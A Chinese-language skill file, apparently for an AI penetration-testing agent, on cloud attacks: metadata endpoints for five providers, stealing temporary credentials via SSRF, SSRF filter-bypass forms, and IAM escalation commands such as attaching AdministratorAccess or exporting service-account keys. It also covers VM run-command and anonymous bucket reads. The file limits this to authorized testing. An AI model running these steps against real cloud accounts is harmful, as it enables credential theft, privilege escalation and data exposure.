---
name: cloud-metadata-and-iam-attacks
description: 云上攻击面——SSRF/XXE 出网或拿到 AK/SK 时用：四家元数据端点、临时凭据换取、IAM 与托管身份提权、对象存储。
category: cloud
layer: technique
tags: [cloud, aws, azure, gcp, aliyun, metadata, iam, ssrf]
---

# 技能：云上攻击面——元数据、临时凭据与 IAM 提权

> **加载判据**：只在「目标在云上、且手里已经有一个能出网的入口」时用。
## 判据：什么时候该走这条链

- 响应头/正文出现云特征：`x-amz-*`、`x-ms-*`、`Server: AmazonS3`、`storage.googleapis.com`、`*.oss-*.aliyuncs.com`、`*.blob.core.windows.net`、`Metadata-Flavor`
- 有一个能控制 URL 的出网点（SSRF 最理想；XXE 外带、命令注入可用 `curl` 也行）
- 前端包/仓库/日志里出现过 `AKIA`、`ASIA`、`AccountKey=`、`client_secret`、`"type": "service_account"`
  → **先在源码与流量里搜凭据，往往比打元数据快**（用 `traffic_search` 搜 `access_key`、`secret`、`private_key`）

## 一、元数据端点速查（四家）

| 厂商 | 基址 | 必备头 |
|---|---|---|
| AWS | `http://169.254.169.254/latest/meta-data/` | IMDSv2：先 `PUT /latest/api/token` 带 `X-aws-ec2-metadata-token-ttl-seconds: 21600`，后续请求带 `X-aws-ec2-metadata-token` |
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | `Metadata: true` |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 无（另有 `X-aliyun-ecs-metadata-token` 形态） |
| 腾讯云 | `http://metadata.tencentyun.com/latest/meta-data/` | 无 |

打之前先确认 IMDSv1 是否还开着——AWS 上 `GET /latest/meta-data/iam/security-credentials/` 直接 200 就是没强制 v2，省掉整个 token 步骤。

**拿凭据的那两跳**：
- AWS：`/latest/meta-data/iam/security-credentials/`（列角色名）→ `/<角色名>/`（返回 `AccessKeyId/SecretAccessKey/Token`）
- GCP：`.../service-accounts/default/token`（直接返回 `access_token`）
- Azure：托管身份的 token 端点，`resource` 换成 `https://storage.azure.com/`、`https://vault.azure.net/` 可分别拿存储与 KeyVault 权限

## 二、用凭据确认身份（第一步永远是它，不是枚举）

```bash
# AWS：拿到的是临时凭据，必须带 session token
AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... aws sts get-caller-identity
# GCP
gcloud auth activate-service-account --key-file sa.json && gcloud config list
# Azure（服务主体）
az login --service-principal -u <appId> -p <secret> --tenant <tenant>
```

`Arn` 里带 `assumed-role/` 或 `aws-service-role/` 说明是实例角色——权限往往比人肉 AK 宽。

## 三、枚举 → 提权（只查不改，改要在授权范围内）

```bash
# AWS：先看自己能干什么，再看能不能自己给自己加权限
aws iam list-attached-user-policies --user-name <me>
aws iam list-user-policies --user-name <me>
# 高危动作（能自授权就要写进报告，不要真提权）
aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default
aws iam attach-user-policy --user-name <me> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# PassRole 组合拳：PassRole + lambda:CreateFunction + InvokeFunction = 以任意角色执行
```

```bash
# GCP：Service Account 的 actAs 与密钥导出是最短路径
gcloud projects list
gcloud iam service-accounts list
gcloud iam service-accounts keys create k.json --iam-account <sa>@<proj>.iam.gserviceaccount.com
```

```bash
# Azure：托管身份 → 看角色分配 → run-command 上机器
az role assignment list --assignee <objectId>
az vm run-command invoke -g <rg> -n <vm> --command-id RunShellScript --scripts "id"
```

**判定口径**：能读到自己没有的凭据/数据，就是越权已成立，写 `record_fact`；只有枚举权限而没有任何敏感数据可读，属信息面，不要直接报 high。

## 四、对象存储（最常见的真实数据泄露面）

```bash
# AWS S3：不带签名先试公开
aws s3 ls s3://<bucket> --no-sign-request
aws s3 cp s3://<bucket>/<key> - --no-sign-request
# GCS
curl -s "https://storage.googleapis.com/storage/v1/b/<bucket>/o?maxResults=20"
# Azure Blob（container 匿名读）
curl -s "https://<account>.blob.core.windows.net/<container>?restype=container&comp=list"
# 阿里云 OSS
curl -s "https://<bucket>.oss-cn-<region>.aliyuncs.com/?list-type=2"
```

桶名从域名、前端配置、证书 SAN、`s3://` 引用里攒。命中后**只列少量对象并证明可读**（`head-object` / 前 1KB），不要把整桶拖下来。

## 五、常见坑与误判

- **SSRF 只能打内网但不出网**：169.254.169.254 是链路本地，很多 SSRF 过滤规则恰好把它和内网一起拦；换 302 重定向、DNS 重绑定、`0xA9FEA9FE`、`[::ffff:169.254.169.254]` 这些形态再试一次。
- **IMDSv2 强制**：只 `GET` 拿不到 token 时别判"没有元数据"，改成两步 `PUT` + 带 token 的 `GET`。
- **拿到 AK 不等于拿到数据**：先用 `sts get-caller-identity` 确认身份，再看 policy；无权限的 403 不是漏洞。
- **别把厂商指纹当漏洞**：`Server: AmazonS3` 只说明用了 S3，是否可匿名列要实测。
- 云控制台/元数据的所有读取都要在授权范围内，写操作（改策略、跑命令）必须在任务约束里明确允许。

## 相关技能

- 出网点构造：`../ssrf-server-side-request-forgery/SKILL.md`、`../xxe-xml-external-entity/SKILL.md`
- 容器与 K8s（云上另一条主线）：`../container-escape-techniques/SKILL.md`、`../kubernetes-pentesting/SKILL.md`
- 凭据哈希与离线破解：`../hash-attack-techniques/SKILL.md`
